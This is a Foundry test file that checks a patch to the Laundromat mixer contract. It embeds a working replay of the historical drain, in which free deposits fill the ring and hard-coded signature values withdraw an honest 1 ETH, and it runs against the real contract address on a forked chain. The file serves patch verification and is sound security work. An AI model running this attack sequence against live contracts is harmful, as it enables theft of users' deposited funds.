// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Laundromat (Apr 2025) free ring-membership drain.
//
// The fix (patch/fix.diff): deposit() enforces `msg.value == payment` again; the check
// was shipped commented out. The patched runtime in
// patch/runtime/0x934cbbe5377358e6712b5f041d90313d935c501c.hex is the patched source
// (patch/src/Laundromat.sol) compiled with the on-chain contract's exact compiler settings
// (solc v0.4.4, optimizer 200 runs); it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-04-Laundromat_exp --match-path test/Laundromat_patch.sol -vv

interface ILaundromatFull {
    function deposit(uint256, uint256) external payable;
    function withdrawStart(uint256[] calldata, uint256, uint256, uint256) external;
    function withdrawStep() external;
    function withdrawFinal() external returns (bool);
    function participants() external view returns (uint256);
    function payment() external view returns (uint256);
    function gotParticipants() external view returns (uint256);
    function pubkeys1(uint256) external view returns (uint256);
}

address constant LAUNDROMAT = 0x934cbbE5377358e6712b5f041D90313d935C501C;
address constant ATTACKER = 0xd6BE07499d408454D090c96bd74A193F61f706F4;
// CREATE(ATTACKER, nonce 0): the historical attack contract. The ring signature below
// commits to this address (withdrawStep hashes withdraw.sender), so the withdrawal only
// closes when it is sent from here.
address constant ATTACK_CONTRACT = 0x2E95CFC93EBb0a2aACE603ed3474d451E4161578;

uint256 constant PK1 = 0x53fc1ed6fc846bb1bb169b59c0f09b68c5489f92a52de825288380980c45ca8a;
uint256 constant PK2 = 0xdd3a0e9477d9e2f82be3b891061fb1d435839c670ff6aa61183f5ee01d52d3b6;

/// The DeFiHackLabs attack from test/Laundromat_exp.sol (the AttackerC constructor body,
/// as in the Playground's LaundromatDrain.run()): 4 deposits, withdrawStart, 5x
/// withdrawStep, withdrawFinal. `perDeposit` is the ETH sent with each deposit: 0 is the
/// attack; `payment` is an honest participant filling the same slots with the same key.
contract RingRunner {
    function run(uint256 perDeposit) external payable {
        for (uint256 d = 0; d < 4; d++) {
            (bool s,) = LAUNDROMAT.call{value: perDeposit}(
                abi.encodeWithSelector(ILaundromatFull.deposit.selector, PK1, PK2)
            );
            require(s);
        }

        uint256[] memory sig = new uint256[](5);
        sig[0] = 0x33f79225929030e6369f0fbf5500142b8a4e10370e35f701a0e5c4d324f098d6;
        sig[1] = 0x93708ff3b6dcb272664acb22881510360a04ca1a0a05a8dda37d06ddc62e5bf0;
        sig[2] = 0xec91250cc040f420bdd11eb4b77cbf1d659ed043e88dbe49b392d44a85453e04;
        sig[3] = 0xddaef0451b6c22a35bc641cd5f66aae904351f8adca3e588f0385d9d0bec542f;
        sig[4] = 0x2652c96f86b22f421949daee41ffef503df3a06072e372de15105d0783bc2ba3;
        (bool s5,) = LAUNDROMAT.call(
            abi.encodeWithSelector(
                ILaundromatFull.withdrawStart.selector,
                sig,
                0xa844d117805bbe3b276c37582fc1f960b5870ccd0d1016ec39a2b32a5bc780cf,
                0x3184ac964636725c9c94d3767739fd89fc58da189ef8579409052b860e00b28f,
                0xd7b3de3e1198ad3c53db7b873132bd16741f130d8fe73e801b281182cc3da487
            )
        );
        require(s5);

        for (uint256 i = 0; i < 5; i++) {
            (bool ss,) = LAUNDROMAT.call(abi.encodeWithSelector(ILaundromatFull.withdrawStep.selector));
            require(ss);
        }

        (bool sf, bytes memory ret) = LAUNDROMAT.call(abi.encodeWithSelector(ILaundromatFull.withdrawFinal.selector));
        require(sf && abi.decode(ret, (bool)));
    }

    receive() external payable {}
}

contract LaundromatPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x934cbbe5377358e6712b5f041d90313d935c501c.hex";
    ILaundromatFull constant L = ILaundromatFull(LAUNDROMAT);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22222687 - 1);
        vm.label(LAUNDROMAT, "Laundromat");
    }

    function _applyPatch() internal {
        vm.etch(LAUNDROMAT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Places the runner at the historical attack-contract address, CREATE(attacker, nonce 0).
    /// It has no constructor or immutables, so its runtime code is all it needs. (A `new` from
    /// this test would land on the test contract's CREATE address, which already holds code in
    /// anvil_state.json: CreateCollision, the same failure as the original testPoC.)
    function _deployRunner() internal returns (RingRunner runner) {
        assertEq(vm.computeCreateAddress(ATTACKER, 0), ATTACK_CONTRACT);
        // (anvil_state.json records this address with placeholder code 0x00 and balance 0.)
        assertEq(ATTACK_CONTRACT.balance, 0);
        vm.etch(ATTACK_CONTRACT, type(RingRunner).runtimeCode);
        runner = RingRunner(payable(ATTACK_CONTRACT));
    }

    /// Control: on the original code the free deposits fill the ring and the honest 1 ETH is withdrawn.
    function test_vulnerable_drainsHonestDeposit() public {
        assertEq(LAUNDROMAT.balance, 1 ether);
        assertEq(L.gotParticipants(), 1);
        RingRunner runner = _deployRunner();
        runner.run(0);
        emit log_named_uint("vulnerable: gotParticipants", L.gotParticipants());
        emit log_named_decimal_uint("vulnerable: attacker contract balance", address(runner).balance, 18);
        emit log_named_decimal_uint("vulnerable: Laundromat balance", LAUNDROMAT.balance, 18);
        assertEq(address(runner).balance, 1 ether, "attacker paid 0 and received 1 ETH");
        assertEq(LAUNDROMAT.balance, 0, "mixer drained");
    }

    /// The patched contract: the same attack reverts on its first free deposit; nothing changes.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        RingRunner runner = _deployRunner();
        vm.expectRevert(bytes(""));
        runner.run(0);
        emit log_named_uint("patched: gotParticipants", L.gotParticipants());
        emit log_named_decimal_uint("patched: attacker contract balance", address(runner).balance, 18);
        emit log_named_decimal_uint("patched: Laundromat balance", LAUNDROMAT.balance, 18);
        assertEq(address(runner).balance, 0, "attacker received nothing");
        assertEq(LAUNDROMAT.balance, 1 ether, "honest deposit still in the mixer");
        assertEq(L.gotParticipants(), 1, "ring not filled");
    }

    /// The mixer still works: deposits must carry exactly `payment`; paid slots fill the ring and
    /// the same withdraw protocol still pays out `payment` against a ring of paid deposits.
    function test_patched_paidDepositsAndWithdrawStillWork() public {
        _applyPatch();
        uint256 payment = L.payment();
        assertEq(payment, 1 ether);

        address alice = makeAddr("alice");
        vm.deal(alice, 2 ether);
        vm.startPrank(alice);
        vm.expectRevert();
        L.deposit{value: payment - 1}(PK1, PK2); // underpaying throws
        vm.expectRevert();
        L.deposit{value: payment + 1}(PK1, PK2); // overpaying throws too
        vm.stopPrank();
        assertEq(L.gotParticipants(), 1, "rejected deposits register nothing");

        RingRunner runner = _deployRunner();
        vm.deal(address(this), 4 ether);
        runner.run{value: 4 ether}(payment);
        emit log_named_uint("patched honest: gotParticipants", L.gotParticipants());
        emit log_named_decimal_uint("patched honest: runner balance after withdraw", address(runner).balance, 18);
        emit log_named_decimal_uint("patched honest: Laundromat balance", LAUNDROMAT.balance, 18);
        assertEq(L.gotParticipants(), 5, "four paid deposits fill the ring");
        assertEq(L.pubkeys1(4), PK1, "key registered");
        assertEq(address(runner).balance, 1 ether, "withdrawFinal paid out `payment`");
        assertEq(LAUNDROMAT.balance, 4 ether, "1 honest + 4 paid - 1 withdrawn");
    }
}
